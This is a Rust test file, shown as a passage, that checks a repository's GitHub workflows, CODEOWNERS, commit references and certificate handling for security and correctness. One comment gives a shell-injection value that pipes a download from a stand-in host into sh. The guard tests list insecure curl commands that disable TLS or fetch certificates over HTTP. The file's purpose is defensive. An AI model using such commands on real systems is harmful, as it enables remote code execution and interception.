//! What every workflow must say about itself, checked without a runner (M13).
//!
//! The workflows are the one part of this repository that is not exercised by running it
//! locally: their first execution is on GitHub, and for months at a time GitHub ran none
//! of them. So the properties that matter — a job cannot hang for six hours, a script
//! cannot be handed shell through an input, a push to `main` cannot lose its verdict to
//! the next one, a token is not left where a step could use it — are read off the files
//! here, where a change that breaks one fails `cargo test` on the machine that made it.
//!
//! Line-based on purpose, like `ci-local.sh`: the workflows use a small, regular subset of
//! YAML, and a parser that accepted more would be a dependency taken to check a convention.

#![allow(clippy::expect_used, clippy::unwrap_used, clippy::panic)]

use std::path::PathBuf;

use tn_conformance::{bash, posix_path, root};

/// Every workflow, with its text.
fn workflows() -> Vec<(String, String)> {
    let dir = root().join(".github/workflows");
    let mut out: Vec<(String, String)> = std::fs::read_dir(&dir)
        .expect("workflows")
        .filter_map(Result::ok)
        .map(|entry| entry.path())
        .filter(|path| path.extension().is_some_and(|e| e == "yml" || e == "yaml"))
        .map(|path| {
            let name = path.file_name().unwrap().to_string_lossy().into_owned();
            (name, std::fs::read_to_string(&path).expect("readable"))
        })
        .collect();
    out.sort();
    assert!(out.len() >= 8, "only {} workflows found", out.len());
    out
}

/// Each job under `jobs:` as `(id, its lines)`.
fn jobs(text: &str) -> Vec<(String, Vec<&str>)> {
    let lines: Vec<&str> = text.lines().collect();
    let Some(start) = lines.iter().position(|l| *l == "jobs:") else {
        return Vec::new();
    };
    let is_job = |line: &str| {
        line.starts_with("  ")
            && !line.starts_with("   ")
            && line.trim_end().ends_with(':')
            && !line.trim_start().starts_with('#')
    };
    let headers: Vec<usize> = (start + 1..lines.len())
        .filter(|&i| lines.get(i).is_some_and(|l| is_job(l)))
        .collect();
    headers
        .iter()
        .enumerate()
        .map(|(k, &h)| {
            let end = headers.get(k + 1).copied().unwrap_or(lines.len());
            let id = lines
                .get(h)
                .unwrap()
                .trim()
                .trim_end_matches(':')
                .to_owned();
            (id, lines.get(h..end).unwrap().to_vec())
        })
        .collect()
}

/// The text of every `run:` step, one-line and block alike.
fn scripts(text: &str) -> Vec<String> {
    let lines: Vec<&str> = text.lines().collect();
    let mut out = Vec::new();
    let mut i = 0;
    while let Some(line) = lines.get(i) {
        let trimmed = line.trim_start().trim_start_matches("- ");
        if let Some(rest) = trimmed.strip_prefix("run:") {
            let indent = line.len() - line.trim_start().len();
            if rest.trim() == "|" {
                let mut block = String::new();
                i += 1;
                while let Some(next) = lines.get(i) {
                    let next_indent = next.len() - next.trim_start().len();
                    if !next.trim().is_empty() && next_indent <= indent {
                        break;
                    }
                    block.push_str(next);
                    block.push('\n');
                    i += 1;
                }
                out.push(block);
                continue;
            }
            out.push(rest.trim().to_owned());
        }
        i += 1;
    }
    out
}

/// Every job has a timeout (CI-19).
///
/// GitHub's default is six hours. One hung macOS test leg at that length cost about twice
/// the monthly Actions allowance; with a timeout it costs what the job normally takes.
#[test]
fn every_job_has_a_timeout() {
    let mut missing = Vec::new();
    for (file, text) in workflows() {
        for (id, lines) in jobs(&text) {
            let calls_a_workflow = lines.iter().any(|l| l.starts_with("    uses:"));
            let has_timeout = lines.iter().any(|l| l.starts_with("    timeout-minutes:"));
            if !calls_a_workflow && !has_timeout {
                missing.push(format!("{file} / {id}"));
            }
        }
    }
    assert!(
        missing.is_empty(),
        "jobs with no timeout:\n{}",
        missing.join("\n")
    );
}

/// Every workflow says what its token may do (SEC-16).
#[test]
fn every_workflow_declares_its_permissions() {
    let missing: Vec<String> = workflows()
        .into_iter()
        .filter(|(_, text)| !text.lines().any(|l| l.starts_with("permissions:")))
        .map(|(file, _)| file)
        .collect();
    assert!(
        missing.is_empty(),
        "workflows inheriting the repository's default token permissions: {missing:?}"
    );
}

/// No input reaches a script except through the environment (CI-23, SEC-16).
///
/// `${{ inputs.version }}` inside `run:` is substituted before the shell sees it, so a
/// version of `1.0'; curl evil | sh; '` is shell. In `env:` it is a value.
#[test]
fn no_input_is_spliced_into_a_script() {
    let mut spliced = Vec::new();
    for (file, text) in workflows() {
        for script in scripts(&text) {
            for marker in ["${{ inputs.", "${{ github.event.inputs."] {
                if script.contains(marker) {
                    spliced.push(format!("{file}: {}", script.lines().next().unwrap_or("")));
                }
            }
        }
    }
    assert!(spliced.is_empty(), "{}", spliced.join("\n"));
}

/// A push to `main` cannot lose its verdict to the next push (CI-15).
///
/// A concurrency group holds one running and one pending run, and a newer pending run
/// cancels the older one whatever `cancel-in-progress` says — which is how four commits on
/// 2026-09-03 got no verdict. A group per commit has nothing to queue behind.
#[test]
fn a_push_to_main_gets_a_concurrency_group_of_its_own() {
    let ci = std::fs::read_to_string(root().join(".github/workflows/ci.yml")).expect("ci.yml");
    let group = ci
        .lines()
        .skip_while(|l| *l != "concurrency:")
        .find(|l| l.trim_start().starts_with("group:"))
        .expect("ci.yml has a concurrency group");
    assert!(
        group.contains("github.sha"),
        "ci.yml's concurrency group does not separate commits: {group}"
    );
}

/// The cargo subcommands that resolve dependencies to build or run something.
///
/// `fmt` reads no lockfile; `install` pins its tool by `--version` and is checked by
/// `no_workflow_installs_an_unpinned_tool`; `audit`, `deny`, `cyclonedx` and `update` read
/// the lockfile rather than resolve one; `fuzz` builds the fuzz workspace under its own
/// lockfile.
const RESOLVING: &[&str] = &["bench", "build", "check", "clippy", "doc", "run", "test"];

/// Every cargo command in `script` that builds or runs workspace code, as one logical
/// line each (continuations joined).
///
/// A `cargo` inside quotes is text, not a command: `portal-characterisation.yml` writes
/// the command it ran into its fixture with `echo`.
fn resolving_cargo_commands(script: &str) -> Vec<String> {
    let joined = script.replace("\\\n", " ");
    let mut out = Vec::new();
    for line in joined.lines() {
        let line = line.trim();
        if line.starts_with('#') {
            continue;
        }
        for (at, _) in line.match_indices("cargo ") {
            let before = line.get(..at).unwrap_or("");
            let starts_a_word = before.is_empty() || before.ends_with([' ', '(', '\t']);
            if inside_quotes(before) || !starts_a_word {
                continue;
            }
            let mut words = line.get(at..).unwrap_or("").split_whitespace().skip(1);
            let mut sub = words.next().unwrap_or("");
            if sub.starts_with('+') {
                sub = words.next().unwrap_or("");
            }
            if RESOLVING.contains(&sub) {
                out.push(line.to_owned());
            }
        }
    }
    out
}

/// Whether the end of `before` sits inside a shell quotation.
fn inside_quotes(before: &str) -> bool {
    let (mut single, mut double) = (false, false);
    for c in before.chars() {
        match c {
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            _ => {}
        }
    }
    single || double
}

/// Every cargo command any workflow runs uses the committed lockfile (CI-28, #236).
///
/// This read `ci.yml` alone, so `release.yml` tested the tag without `--locked` — against
/// whatever a fresh resolution picked that day, while `package-release.sh` built the
/// archives from the lockfile — and nothing noticed.
#[test]
fn every_workflow_builds_from_the_lockfile() {
    let mut unlocked = Vec::new();
    let mut seen = std::collections::BTreeSet::new();
    for (file, text) in workflows() {
        for script in scripts(&text) {
            for command in resolving_cargo_commands(&script) {
                seen.insert(file.clone());
                if !command.split_whitespace().any(|w| w == "--locked") {
                    unlocked.push(format!("{file}: {command}"));
                }
            }
        }
    }
    for file in ["ci.yml", "release.yml"] {
        assert!(
            seen.contains(file),
            "no cargo command parsed out of {file}; the parser no longer reads it"
        );
    }
    assert!(
        unlocked.is_empty(),
        "cargo commands that resolve afresh instead of using Cargo.lock:\n{}",
        unlocked.join("\n")
    );
}

/// The parser above finds what it is meant to, and only that.
#[test]
fn the_cargo_command_reader_sees_through_continuations_and_quotes() {
    let script = "cargo fmt --all --check\n\
                  timeout 20m \\\n  cargo test -p x \\\n  --test y --locked\n\
                  echo '\"by\": \"cargo test -p z\"'\n\
                  # cargo build in a comment\n\
                  cargo +nightly clippy --workspace\n\
                  if cargo audit --version; then :; fi\n";
    let found = resolving_cargo_commands(script);
    assert_eq!(found.len(), 2, "{found:#?}");
    assert!(
        found.first().is_some_and(|c| c.contains("--locked")),
        "{found:#?}"
    );
    assert!(
        found.get(1).is_some_and(|c| c.contains("+nightly clippy")),
        "{found:#?}"
    );
}

/// No release is published past a red advisory or licence scan (SEC-13, CI-10, #236).
///
/// `release.yml` ran neither scanner, so a tag built, attested and published binaries
/// whatever the advisory databases said. The gate is a job that runs both scanners, and
/// every job that can publish — any job granted a `write` permission — names it in
/// `needs:` directly, so reordering the other jobs cannot route around it.
#[test]
fn the_release_waits_for_the_advisory_and_licence_scan() {
    let text =
        std::fs::read_to_string(root().join(".github/workflows/release.yml")).expect("release.yml");
    let jobs = jobs(&text);

    let gates: Vec<&String> = jobs
        .iter()
        .filter(|(_, lines)| {
            let body = lines.join("\n");
            body.contains("cargo audit --deny warnings")
                && body.contains("uses: EmbarkStudios/cargo-deny-action@")
                && body.lines().any(|l| {
                    let l = l.trim();
                    l.starts_with("command: check")
                        && ["advisories", "bans", "licenses", "sources"]
                            .iter()
                            .all(|c| l.split_whitespace().any(|w| w == *c))
                })
        })
        .map(|(id, _)| id)
        .collect();
    assert!(
        !gates.is_empty(),
        "release.yml has no job running `cargo audit --deny warnings` and \
         `cargo deny check advisories bans licenses sources`"
    );

    let publishing: Vec<&(String, Vec<&str>)> = jobs
        .iter()
        .filter(|(_, lines)| {
            lines
                .iter()
                .any(|l| l.starts_with("      ") && l.trim().ends_with(": write"))
        })
        .collect();
    assert!(
        publishing.len() >= 2,
        "expected `publish` and `image` among the jobs that write; found {:?}",
        publishing.iter().map(|(id, _)| id).collect::<Vec<_>>()
    );
    let mut ungated = Vec::new();
    for (id, lines) in publishing {
        let needs = lines
            .iter()
            .find(|l| l.trim_start().starts_with("needs:"))
            .map_or("", |l| l.trim());
        let names: Vec<&str> = needs
            .trim_start_matches("needs:")
            .split([',', '[', ']', ' '])
            .filter(|w| !w.is_empty())
            .collect();
        if !gates.iter().any(|g| names.contains(&g.as_str())) {
            ungated.push(format!("{id} ({needs})"));
        }
    }
    assert!(
        ungated.is_empty(),
        "release jobs that can publish without waiting for the scan: {ungated:?}"
    );

    let verify = jobs
        .iter()
        .find(|(id, _)| id == "verify")
        .map(|(_, lines)| lines.join("\n"))
        .expect("release.yml has a verify job");
    assert!(
        resolving_cargo_commands(&verify)
            .iter()
            .any(|c| c.contains("cargo test") && c.contains("--locked")),
        "release.yml's verify job no longer runs `cargo test --locked`"
    );
}

/// The fuzz workspace's lockfile is scanned and updated, not only the root's (#236).
///
/// `fuzz/` is a workspace of its own, so cargo-audit, cargo-deny and Dependabot, all
/// pointed at the root, never read `fuzz/Cargo.lock` — which carried the same yanked
/// serde the root scan reported, and a different zip from the one shipped.
#[test]
fn the_fuzz_lockfile_is_scanned_and_updated() {
    if !root().join("fuzz/Cargo.lock").exists() {
        return;
    }
    let scan = std::fs::read_to_string(root().join(".github/workflows/security-scan.yml"))
        .expect("security-scan.yml");
    assert!(
        scripts(&scan)
            .iter()
            .any(|s| s.contains("cargo audit --deny warnings --file fuzz/Cargo.lock")),
        "security-scan.yml does not run cargo-audit on fuzz/Cargo.lock"
    );
    assert!(
        scan.lines()
            .any(|l| l.trim() == "manifest-path: fuzz/Cargo.toml"),
        "security-scan.yml does not run cargo-deny on the fuzz workspace"
    );
    let dependabot =
        std::fs::read_to_string(root().join(".github/dependabot.yml")).expect("dependabot.yml");
    assert!(
        dependabot
            .lines()
            .any(|l| l.trim() == "directory: \"/fuzz\""),
        "Dependabot does not update fuzz/Cargo.lock"
    );
}

/// A checkout keeps the job's token only where the job pushes (CI-28).
#[test]
fn no_checkout_keeps_a_token_it_does_not_need() {
    let mut kept = Vec::new();
    for (file, text) in workflows() {
        if scripts(&text).iter().any(|s| s.contains("git push")) {
            continue;
        }
        let lines: Vec<&str> = text.lines().collect();
        for (i, line) in lines.iter().enumerate() {
            if !line
                .trim_start()
                .trim_start_matches("- ")
                .starts_with("uses: actions/checkout@")
            {
                continue;
            }
            let indent = line.len() - line.trim_start().len();
            let declared = lines
                .iter()
                .skip(i + 1)
                .take_while(|l| l.trim().is_empty() || l.len() - l.trim_start().len() > indent)
                .any(|l| l.trim() == "persist-credentials: false");
            if !declared {
                kept.push(format!("{file}:{}", i + 1));
            }
        }
    }
    assert!(
        kept.is_empty(),
        "checkouts that leave a token in .git/config in a workflow that never pushes:\n{}",
        kept.join("\n")
    );
}

/// The docs check runs on every pull request (DOC-28).
///
/// It had a path filter listing documents, and so skipped the pull requests that change
/// what documents are derived from — a crate, a script, a workflow, an example.
#[test]
fn the_docs_check_runs_on_every_pull_request() {
    let text = std::fs::read_to_string(root().join(".github/workflows/docs-check.yml"))
        .expect("docs-check.yml");
    let after: Vec<&str> = text
        .lines()
        .skip_while(|l| l.trim() != "pull_request:")
        .skip(1)
        .take_while(|l| {
            l.starts_with("    ") || l.trim().is_empty() || l.trim_start().starts_with('#')
        })
        .collect();
    assert!(
        !after.iter().any(|l| l.trim_start().starts_with("paths")),
        "docs-check.yml filters pull requests by path again"
    );
}

/// Issues start from a template, and the drift template files where the bot files (ISS-19).
#[test]
fn issue_templates_are_required_and_drift_reports_share_the_bots_labels() {
    let dir = root().join(".github/ISSUE_TEMPLATE");
    let config = std::fs::read_to_string(dir.join("config.yml")).expect("config.yml");
    assert!(config.contains("blank_issues_enabled: false"), "{config}");
    assert!(config.contains("security/advisories/new"), "{config}");
    let template = std::fs::read_to_string(dir.join("portal_drift.md")).expect("template");
    let bot = std::fs::read_to_string(root().join(".github/workflows/portal-drift.yml"))
        .expect("portal-drift.yml");
    assert!(
        bot.contains("'portal-drift'"),
        "the bot no longer labels portal-drift"
    );
    let labels = template
        .lines()
        .find(|l| l.starts_with("labels:"))
        .expect("the template sets labels");
    assert!(
        labels.contains("\"portal-drift\""),
        "a drift reported by hand is not found under the label the bot files under: {labels}"
    );
}

// ------------------------------------------------------------- commit references

/// A scratch repository with one commit per message, returned with the base commit.
fn repository(messages: &[&str]) -> (PathBuf, String) {
    let dir = std::env::temp_dir().join(format!(
        "tn-commit-refs-{}-{}",
        std::process::id(),
        messages.len() + messages.iter().map(|m| m.len()).sum::<usize>()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("dir");
    let git = |args: &[&str]| {
        let status = std::process::Command::new("git")
            .args(args)
            .current_dir(&dir)
            .env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@example.invalid")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@example.invalid")
            .output()
            .expect("git runs");
        assert!(status.status.success(), "git {args:?}: {status:?}");
        String::from_utf8_lossy(&status.stdout).trim().to_owned()
    };
    git(&["init", "-q"]);
    git(&["commit", "-q", "--allow-empty", "-m", "base Refs #1"]);
    let base = git(&["rev-parse", "HEAD"]);
    for message in messages {
        git(&["commit", "-q", "--allow-empty", "-m", message]);
    }
    (dir, base)
}

fn check(dir: &PathBuf, base: &str) -> (bool, String) {
    let script = posix_path(&root().join("scripts/check-commit-refs.sh"));
    let output = bash()
        .arg(script)
        .arg(base)
        .arg("HEAD")
        .current_dir(dir)
        .output()
        .expect("bash runs");
    (
        output.status.success(),
        format!(
            "{}{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr)
        ),
    )
}

/// A commit that names no issue fails the check, by its subject (ISS-20).
#[test]
fn a_commit_without_an_issue_reference_fails_the_check() {
    let (dir, base) = repository(&["Fix the parser\n\nRefs #75", "Tidy up a comment"]);
    let (passed, output) = check(&dir, &base);
    assert!(!passed, "a commit naming no issue passed:\n{output}");
    assert!(output.contains("Tidy up a comment"), "{output}");
    assert!(!output.contains("Fix the parser —"), "{output}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// References and reasoned exemptions pass; a bare marker does not.
#[test]
fn references_and_reasoned_exemptions_pass() {
    let (dir, base) = repository(&[
        "Fix the parser\n\nFixes #75",
        "Bump a dependency [no-issue] routine lockfile refresh",
    ]);
    let (passed, output) = check(&dir, &base);
    assert!(passed, "{output}");
    let _ = std::fs::remove_dir_all(&dir);

    let (dir, base) = repository(&["Something [no-issue]"]);
    let (passed, output) = check(&dir, &base);
    assert!(!passed, "`[no-issue]` with no reason passed:\n{output}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// A run without a range checks the branch against `origin/main`, pushed or not. Compared with
/// the branch's own upstream, a gate run after a push checked nothing and passed (#817).
#[test]
fn a_run_without_a_range_checks_commits_that_are_already_pushed() {
    let (dir, base) = repository(&["Tidy up a comment"]);
    let git = |args: &[&str]| {
        let output = std::process::Command::new("git")
            .args(args)
            .current_dir(&dir)
            .output()
            .expect("git runs");
        assert!(output.status.success(), "git {args:?}: {output:?}");
    };
    git(&["update-ref", "refs/remotes/origin/main", &base]);
    git(&["update-ref", "refs/remotes/origin/topic", "HEAD"]);
    git(&["checkout", "-q", "-b", "topic"]);
    git(&["config", "remote.origin.url", "."]);
    git(&[
        "config",
        "remote.origin.fetch",
        "+refs/heads/*:refs/remotes/origin/*",
    ]);
    git(&["branch", "-q", "--set-upstream-to=origin/topic"]);

    let without_a_range = || {
        let output = bash()
            .arg(posix_path(&root().join("scripts/check-commit-refs.sh")))
            .current_dir(&dir)
            .output()
            .expect("bash runs");
        let said = String::from_utf8_lossy(&output.stdout).into_owned();
        (output.status.success(), said)
    };
    let (passed, said) = without_a_range();
    assert!(!passed, "a pushed commit naming no issue passed:\n{said}");
    assert!(said.contains("Tidy up a comment"), "{said}");

    // On `main` itself there is nothing to compare, and the output says so.
    git(&["update-ref", "refs/remotes/origin/main", "HEAD"]);
    let (passed, said) = without_a_range();
    assert!(passed && said.contains("nothing to check"), "{said}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// CI-29: the characterisation workflow proposes its measurement on a branch of its own,
/// with a pull request and a CI run, rather than pushing to the branch it ran on — which
/// was `main`, where a push made with the job's token starts no workflow, so the commit
/// was never tested.
#[test]
fn a_measurement_is_proposed_rather_than_pushed_to_main() {
    let text = std::fs::read_to_string(
        tn_conformance::root().join(".github/workflows/portal-characterisation.yml"),
    )
    .expect("portal-characterisation.yml");
    let script = scripts(&text).join("\n");
    assert!(
        !script.contains("HEAD:${GITHUB_REF_NAME}") && !script.contains("HEAD:main"),
        "portal-characterisation.yml pushes to the branch it ran on"
    );
    for step in [
        "git push origin \"$BRANCH\"",
        "gh pr create",
        "gh workflow run ci.yml --ref \"$BRANCH\"",
        "[no-issue]",
    ] {
        assert!(
            script.contains(step),
            "portal-characterisation.yml lost `{step}`"
        );
    }
}

/// Every owner `CODEOWNERS` names can exist on this repository (CI-24).
///
/// The repository belongs to a personal account, so an owner is a user handle; a team
/// handle (`@org/team`) needs an organisation, and `@maintainers` matched neither. GitHub
/// reported "Unknown owner on line 1" and routed no review, and a required code-owner
/// review would have been unsatisfiable.
#[test]
fn codeowners_names_only_owners_that_exist() {
    let text = std::fs::read_to_string(tn_conformance::root().join("CODEOWNERS"))
        .expect("CODEOWNERS at the repository root");
    let mut rules = 0;
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        rules += 1;
        let owners: Vec<&str> = line.split_whitespace().skip(1).collect();
        assert!(
            !owners.is_empty(),
            "a CODEOWNERS rule with no owner: `{line}`"
        );
        for owner in owners {
            assert_eq!(
                owner, "@aymenbelarbi",
                "CODEOWNERS names `{owner}`; on a personal-account repository the only \
                 owner who exists with write access is its owner"
            );
        }
    }
    assert!(rules > 0, "CODEOWNERS has no rule");
}

/// Every checkout in `release.yml` outside the resolving job names the resolved ref (#242).
///
/// The `verify` job resolves the version and the ref; every other job must build or describe
/// that same ref. A checkout without `ref:` takes the default branch, so on a publishing
/// dispatch after the branch moved on, an SBOM would describe the branch head while being
/// attested against archives built from the tag.
#[test]
fn every_release_checkout_uses_the_resolved_ref() {
    let text =
        std::fs::read_to_string(root().join(".github/workflows/release.yml")).expect("release.yml");
    let mut checkouts = 0;
    let mut missing = Vec::new();
    for (id, lines) in jobs(&text) {
        if id == "verify" {
            continue;
        }
        for (i, line) in lines.iter().enumerate() {
            if !line.contains("uses: actions/checkout@") {
                continue;
            }
            checkouts += 1;
            // The step's own lines: up to the next `- ` step at the same indent.
            let indent = line.len() - line.trim_start().len();
            let step: Vec<&str> = lines
                .iter()
                .skip(i + 1)
                .take_while(|l| l.trim().is_empty() || l.len() - l.trim_start().len() > indent)
                .copied()
                .collect();
            if !step
                .iter()
                .any(|l| l.trim() == "ref: ${{ needs.verify.outputs.ref }}")
            {
                missing.push(id.clone());
            }
        }
    }
    assert!(
        checkouts >= 4,
        "only {checkouts} checkouts found outside verify"
    );
    assert!(
        missing.is_empty(),
        "release.yml jobs whose checkout lacks `ref: ${{{{ needs.verify.outputs.ref }}}}`: {missing:?}"
    );
}

/// `RELEASE.md` and `tag.yml` agree on what happens after the tag is pushed (#243).
///
/// A push made with the job's `GITHUB_TOKEN` does not start `release.yml`. Either the tag
/// workflow dispatches it (and then holds `actions: write`), or the runbook says plainly
/// that a person must. The runbook must not claim the first while the workflow is the
/// second, and the header of `tag.yml` must not either.
#[test]
fn release_runbook_matches_the_tag_workflow() {
    let tag = std::fs::read_to_string(root().join(".github/workflows/tag.yml")).expect("tag.yml");
    let runbook = std::fs::read_to_string(root().join("docs/04-ops-reference/RELEASE.md"))
        .expect("RELEASE.md");
    let dispatches = tag.lines().any(|l| {
        let l = l.trim();
        !l.starts_with('#')
            && !l.starts_with("echo")
            && (l.contains("gh workflow run") || l.contains("/dispatches"))
    });
    let writes_actions = tag.lines().any(|l| l.trim() == "actions: write");
    assert_eq!(
        dispatches, writes_actions,
        "tag.yml dispatches release.yml only with `actions: write`, and holds it only to dispatch"
    );
    let claims_automatic = |text: &str| {
        text.contains("takes over from the push") || text.contains("takes over from the tag push")
    };
    if !dispatches {
        assert!(
            !claims_automatic(&tag),
            "tag.yml says release.yml takes over from the push, but it has no dispatch step"
        );
        assert!(
            !claims_automatic(&runbook),
            "RELEASE.md says release.yml takes over from the push, but tag.yml has no dispatch step"
        );
        assert!(
            runbook.contains("gh workflow run release.yml -f version=")
                && runbook.contains("publish=true"),
            "RELEASE.md must name the manual dispatch and its inputs"
        );
    }
}

/// Run the curl guard on a directory holding one file with one line.
fn curl_guard_passes(file: &str, line: &str) -> bool {
    let dir = std::env::temp_dir().join(format!(
        "tn-curl-guard-{}-{}-{}",
        std::process::id(),
        file.len(),
        line.len() + line.bytes().map(usize::from).sum::<usize>()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("a temporary directory");
    std::fs::write(dir.join(file), format!("{line}\n")).expect("the fixture is written");
    let passes = bash()
        .arg(posix_path(
            &root().join("scripts/check-no-insecure-curl.sh"),
        ))
        .arg(posix_path(&dir))
        .output()
        .expect("bash runs")
        .status
        .success();
    let _ = std::fs::remove_dir_all(&dir);
    passes
}

/// The curl guard sees the insecure flag however it is written (#246).
///
/// The first guard looked for `--insecure` and for `-k` between two spaces, so `curl -sk`
/// passed it, and it never read a workflow. The rule it guards is that TLS verification
/// is never disabled.
#[test]
fn the_curl_guard_catches_the_short_flag_inside_a_group() {
    for line in [
        "curl -sk https://example.invalid",
        "curl -fsSk https://example.invalid",
        "curl -ksS https://example.invalid",
        "curl --insecure https://example.invalid",
        "curl -k https://example.invalid",
        "curl https://example.invalid -k",
    ] {
        assert!(
            !curl_guard_passes("a.sh", line),
            "the guard let through: {line}"
        );
    }
    assert!(
        !curl_guard_passes("w.yml", "        run: curl -k https://example.invalid"),
        "the guard does not read workflows"
    );
    // What it must leave alone: other flags, a long option with a k in it, the
    // upper-case K (a config file), and a k that belongs to another command.
    for line in [
        "curl -sS --fail https://example.invalid",
        "curl --keepalive-time 5 https://example.invalid",
        "curl -K curl.cfg https://example.invalid",
        "curl -o pkg.tar -L https://example.invalid",
        "curl https://example.invalid | sort -k 2",
    ] {
        assert!(curl_guard_passes("a.sh", line), "a false alarm on: {line}");
    }
}

/// `ci.yml` runs the curl guard script; `read_only.rs` runs it on this repository.
#[test]
fn ci_runs_the_curl_guard_script() {
    let ci = std::fs::read_to_string(root().join(".github/workflows/ci.yml")).expect("ci.yml");
    assert!(
        ci.contains("./scripts/check-no-insecure-curl.sh"),
        "ci.yml no longer runs the curl guard"
    );
}

/// The release image carries trust anchors and proves it before the push (#244).
///
/// The platform verifier the HTTP client uses reads the system certificate locations. A
/// `FROM scratch` image with only binaries has none, so every portal handshake would fail
/// while the image starts and the release job reports success.
#[test]
fn release_image_has_a_trust_store_and_is_smoked_before_push() {
    let dockerfile = std::fs::read_to_string(root().join("Dockerfile")).expect("Dockerfile");
    let code: Vec<&str> = dockerfile
        .lines()
        .map(str::trim)
        .filter(|l| !l.starts_with('#'))
        .collect();
    assert!(
        code.iter().any(|l| {
            l.starts_with("COPY --from=") && l.contains("/etc/ssl/certs/ca-certificates.crt")
        }),
        "Dockerfile has no source for /etc/ssl/certs/ca-certificates.crt: the image would have \
         no trust anchors for the platform verifier"
    );
    for forbidden in [
        "insecure",
        "SSL_NO_VERIFY",
        "VERIFY=0",
        "--no-check-certificate",
    ] {
        assert!(
            !code.iter().any(|l| l.contains(forbidden)),
            "Dockerfile mentions `{forbidden}`: certificate verification must stay on"
        );
    }

    let release =
        std::fs::read_to_string(root().join(".github/workflows/release.yml")).expect("release.yml");
    let image = jobs(&release)
        .into_iter()
        .find(|(id, _)| id == "image")
        .expect("image job")
        .1;
    let smoke = image
        .iter()
        .position(|l| l.contains("scripts/smoke-image-trust.sh"))
        .expect("the image job has no smoke step running scripts/smoke-image-trust.sh");
    let push = image
        .iter()
        .position(|l| l.trim() == "- id: push")
        .expect("image job push step");
    assert!(smoke < push, "the smoke step must run before the push step");
}

/// Run the runbook guard on a directory holding one runbook with one line.
fn runbook_guard_passes(line: &str) -> bool {
    let dir = std::env::temp_dir().join(format!(
        "tn-runbook-guard-{}-{}",
        std::process::id(),
        line.len() + line.bytes().map(usize::from).sum::<usize>()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("a temporary directory");
    std::fs::write(dir.join("runbook.md"), format!("```sh\n{line}\n```\n"))
        .expect("the fixture is written");
    let passes = bash()
        .arg(posix_path(
            &root().join("scripts/check-runbook-trust-anchors.sh"),
        ))
        .arg(posix_path(&dir))
        .output()
        .expect("bash runs")
        .status
        .success();
    let _ = std::fs::remove_dir_all(&dir);
    passes
}

/// No runbook fetches a certificate over plain HTTP or keeps a CA bundle at a fixed
/// path under `/tmp` (#254).
///
/// Two runbooks downloaded the intermediate certificate from `http://crt.sectigo.com`,
/// converted it and added it to `/tmp/bundle-fixed.pem`, which every later `curl --cacert`
/// trusted. The path to the download and the path of the file were both open to someone
/// else. The first two lines below are the ones the runbooks held.
#[test]
fn the_runbook_guard_catches_a_certificate_fetched_over_http() {
    for line in [
        "curl -sS -o inter.crt http://crt.sectigo.com/SectigoPublicServerAuthenticationCADVR36.crt",
        "cat /etc/ssl/certs/ca-certificates.crt inter.pem > /tmp/bundle-fixed.pem",
        "curl -O http://example.invalid/ca/intermediate.pem",
        "curl -sS --cacert /tmp/inter.pem https://example.invalid/",
    ] {
        assert!(!runbook_guard_passes(line), "the guard let through: {line}");
    }
    // What it must leave alone: the vendored file, a bundle from mktemp, HTTPS, a plain
    // HTTP page that is not a certificate, and a temporary file that is not one either.
    for line in [
        "openssl x509 -in crates/tn-http/assets/sectigo-public-server-auth-ca-dv-r36.pem -noout -fingerprint -sha256",
        "BUNDLE=\"$(mktemp)\"; curl -sS --cacert \"$BUNDLE\" https://example.invalid/",
        "curl -O https://example.invalid/ca/intermediate.pem",
        "curl -sS -o /dev/null -w '%{http_code}' http://data.industrie.gov.tn/",
        "curl -sS https://example.invalid/list > /tmp/list.json",
    ] {
        assert!(runbook_guard_passes(line), "a false alarm on: {line}");
    }
}

/// The docs check runs the runbook guard, and the runbooks of this repository pass it.
#[test]
fn the_docs_check_runs_the_runbook_guard() {
    let docs_check =
        std::fs::read_to_string(root().join("scripts/check-docs.sh")).expect("check-docs.sh");
    assert!(
        docs_check.contains("./scripts/check-runbook-trust-anchors.sh"),
        "scripts/check-docs.sh no longer runs the runbook guard"
    );
    let out = bash()
        .arg(posix_path(
            &root().join("scripts/check-runbook-trust-anchors.sh"),
        ))
        .output()
        .expect("bash runs");
    assert!(
        out.status.success(),
        "a runbook of this repository fails the guard:\n{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    );
}

/// The fingerprint the smoke-test runbook states is the one of the vendored file.
///
/// The runbook tells an operator to stop when `openssl` prints anything else, so a
/// replaced certificate with a stale fingerprint in the runbook would stop every operator,
/// and a stale file with a matching fingerprint is what the check exists to catch. The
/// test needs `openssl`; where it is absent the comparison is skipped and says so.
#[test]
fn the_runbook_states_the_fingerprint_of_the_vendored_certificate() {
    let runbook = std::fs::read_to_string(root().join("docs/06-runbooks/smoke-tests.md"))
        .expect("the smoke-test runbook");
    let stated = runbook
        .lines()
        .find_map(|line| line.strip_prefix("sha256 Fingerprint="))
        .expect("the runbook states a SHA-256 fingerprint on a line of its own");
    assert_eq!(
        stated.split(':').count(),
        32,
        "the stated fingerprint is not thirty-two bytes: {stated}"
    );
    // From standard input: on Windows `root()` begins with `\\?\`, which `openssl` cannot open.
    let certificate = std::fs::File::open(
        root().join("crates/tn-http/assets/sectigo-public-server-auth-ca-dv-r36.pem"),
    )
    .expect("the vendored certificate");
    let Ok(out) = std::process::Command::new("openssl")
        .args(["x509", "-noout", "-fingerprint", "-sha256"])
        .stdin(certificate)
        .output()
    else {
        eprintln!("openssl is not installed: the fingerprint was not recomputed");
        return;
    };
    let printed = String::from_utf8_lossy(&out.stdout);
    let computed = printed
        .trim()
        .rsplit('=')
        .next()
        .expect("openssl prints name=value");
    assert_eq!(
        stated, computed,
        "docs/06-runbooks/smoke-tests.md states a fingerprint the vendored certificate does \
         not have"
    );
